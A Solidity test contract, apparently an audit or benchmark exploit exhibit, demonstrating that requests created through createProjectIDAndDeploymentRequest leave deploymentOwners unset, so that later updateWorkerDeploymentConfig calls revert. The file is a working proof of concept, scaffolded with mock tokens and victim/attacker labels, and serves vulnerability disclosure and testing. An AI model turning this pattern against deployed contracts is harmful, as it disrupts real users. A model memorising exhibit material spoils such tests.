// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L00_r4 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        _setupPayment();

        // Control: request created via createAgentWithToken records deploymentOwners
        bytes32 p1 = bytes32(uint256(1));
        vm.startPrank(user);
        bytes32 r1 = blueprint.createAgentWithToken(p1, "proposal", address(0), "url", address(mockToken));
        blueprint.submitDeploymentRequest(p1, r1);
        vm.stopPrank();

        // Probe before: legitimate update on control request succeeds
        vm.prank(user);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(blueprint.updateWorkerDeploymentConfig, (address(mockToken), p1, r1, "updated"))
        );
        assertTrue(okBefore, "control update should succeed");

        // Attacker creates a request via the buggy path (deploymentOwners left unset)
        bytes32 p2 = bytes32(uint256(2));
        vm.startPrank(user);
        bytes32 r2 = blueprint.createProjectIDAndDeploymentRequest(p2, "proposal", "url");
        blueprint.submitDeploymentRequest(p2, r2);
        vm.stopPrank();

        // Probe after: fresh legitimate update on the new request must revert
        vm.prank(user);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(blueprint.updateWorkerDeploymentConfig, (address(mockToken), p2, r2, "updated"))
        );
        assertFalse(okAfter, "update should be blocked");
    }
}
